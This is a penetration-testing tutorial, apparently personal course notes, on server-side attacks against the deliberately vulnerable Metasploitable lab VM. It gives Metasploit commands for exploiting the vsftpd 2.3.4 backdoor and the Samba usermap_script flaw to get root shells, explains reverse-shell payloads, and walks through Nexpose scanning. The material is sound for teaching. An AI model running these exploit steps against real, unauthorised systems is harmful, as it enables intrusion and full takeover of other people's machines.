# Gaining Access To Computers

## Gaining Access To Computers Introduction

Getting onto a network is one thing. Getting into individual machines is another. This section covers both approaches:

- **Server-side attacks** — exploit vulnerabilities in services running on the target. No user interaction needed.
- **Client-side attacks** — get the target to run something malicious. The service isn't vulnerable — the user is.

The tool at the center of most of this is **Metasploit** — a framework for finding, exploiting, and post-exploiting vulnerabilities.

---

# Gaining Access - Server Side Attacks

## Installing Metasploitable as a Virtual Machine

Metasploitable is a deliberately vulnerable Linux VM built for practicing exploitation. It runs intentionally outdated, misconfigured, and vulnerable services.

```bash
# Download Metasploitable 2 from SourceForge or the Rapid7 site
# It comes as a .vmdk (virtual disk) — import into VirtualBox:

# 1. VirtualBox → New
# 2. Name: Metasploitable, Type: Linux, Version: Ubuntu (32-bit)
# 3. When asked for a hard disk — use existing virtual hard disk file
# 4. Point to the downloaded .vmdk
# 5. Network: Host-Only (same as Kali)
```

Default credentials: `msfadmin / msfadmin`

Get the IP:
```bash
# On the Metasploitable machine
ifconfig
# Note the IP — usually 192.168.x.x
```

---

## Introduction to Server-Side Attacks

A server-side attack exploits a vulnerability in a service listening on a port. The service has a bug — a buffer overflow, a code execution flaw, a misconfiguration — and I exploit it remotely.

The general process:
1. Discover open ports and running services (`nmap`)
2. Identify the version of each service
3. Search for vulnerabilities in that version
4. Find or write an exploit
5. Run the exploit to get a shell

No user interaction is needed. The target doesn't have to click anything — they just have to be running the vulnerable service.

---

## Basic Information Gathering & Exploitation

### Scanning Metasploitable

```bash
sudo nmap -sV -O 192.168.1.X
```

Metasploitable runs a huge number of vulnerable services:

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 |
| 22 | SSH | OpenSSH 4.7 |
| 23 | Telnet | |
| 25 | SMTP | Postfix |
| 80 | HTTP | Apache 2.2.8 |
| 3306 | MySQL | 5.0.51 |
| 5432 | PostgreSQL | 8.3 |
| 8180 | HTTP | Apache Tomcat |

Every one of these has known vulnerabilities.

### Searching for exploits

```bash
# Start Metasploit
msfconsole

# Search for exploits for a specific service/version
search vsftpd
search type:exploit name:vsftpd

# Or search by CVE
search cve:2011-2523
```

---

## Hacking a Remote Server Using a Basic Metasploit Exploit

### Exploiting vsftpd 2.3.4

vsftpd 2.3.4 had a backdoor planted in its source code in 2011. Triggering the backdoor opens a shell on port 6200.

```bash
msfconsole

use exploit/unix/ftp/vsftpd_234_backdoor
show options

set RHOSTS 192.168.1.X    # target IP
run
```

If successful, I get a shell. Check with:

```bash
whoami     # root
id
```

### Understanding Metasploit structure

```
use exploit/<path>       # select an exploit module
show options             # show required settings
set <OPTION> <value>     # configure an option
show payloads            # list available payloads
set PAYLOAD <payload>    # choose a payload
run (or exploit)         # launch the attack
```

---

## Exploiting a Code Execution Vulnerability to Hack a Remote Server

### Exploiting Samba on Metasploitable

Samba (SMB for Linux) on Metasploitable runs a vulnerable version with a command injection flaw.

```bash
msfconsole

search samba usermap
use exploit/multi/samba/usermap_script

show options
set RHOSTS 192.168.1.X
run
```

This gives a root shell via the Samba vulnerability without needing any credentials.

### What a payload is

The exploit gets code execution. The **payload** is what that code does once I have execution.

| Payload type | What it does |
|---|---|
| `shell/bind_tcp` | Opens a listening port on the target — I connect to it |
| `shell/reverse_tcp` | Target connects back to my machine |
| `meterpreter/reverse_tcp` | Reverse shell with Meterpreter (powerful, feature-rich) |

Reverse TCP is usually better because firewalls often block inbound connections but allow outbound.

---

## Nexpose - Installing Nexpose

Nexpose (now called InsightVM) is a vulnerability scanner by Rapid7 — the same company behind Metasploit. It scans a network, finds vulnerabilities, and generates a prioritized report.

```bash
# Download the Linux installer from rapid7.com (requires free registration)
chmod +x Rapid7Setup-Linux64.bin
sudo ./Rapid7Setup-Linux64.bin

# Start the service
sudo systemctl start nexposeconsole

# Access the web UI
# https://localhost:3780
# Default login set during installation
```

---

## Nexpose - Scanning a Target Server For Vulnerabilities

In the Nexpose web UI:

1. **Assets** → **Create Site**
2. Give it a name and add the target IP (e.g. 192.168.1.X)
3. Select a scan template — "Full Audit" for comprehensive coverage
4. Save and click **Scan**

The scan runs active probes against all open ports and services. It takes a few minutes for a single host.

---

## Nexpose - Analysing Scan Results & Generating Reports

Once the scan completes:

- View the **risk score** for the asset
- Browse **vulnerabilities** sorted by severity (Critical → High → Medium → Low → Info)
- Each vulnerability shows the CVE ID, CVSS score, description, and remediation guidance
- Many have a direct link to Metasploit modules

### Generating a report

1. **Reports** → **Create Report**
2. Choose a format (PDF, HTML, CSV)
3. Select the scan/site
4. Run the report

The report is useful for showing clients what was found and what needs fixing — this is the deliverable in a real pentest engagement.

---

## Server-Side Attacks Conclusion

The core takeaways:

- Always scan first — know what's running before trying to exploit
- Version numbers matter — old software = known vulnerabilities
- Metasploit makes exploitation accessible but understanding what the exploit does is more valuable than just running it
- In real engagements, document everything: what was scanned, what was found, what was exploited, and what access was obtained

---


_@kayShahbaaz (kayn0x)_
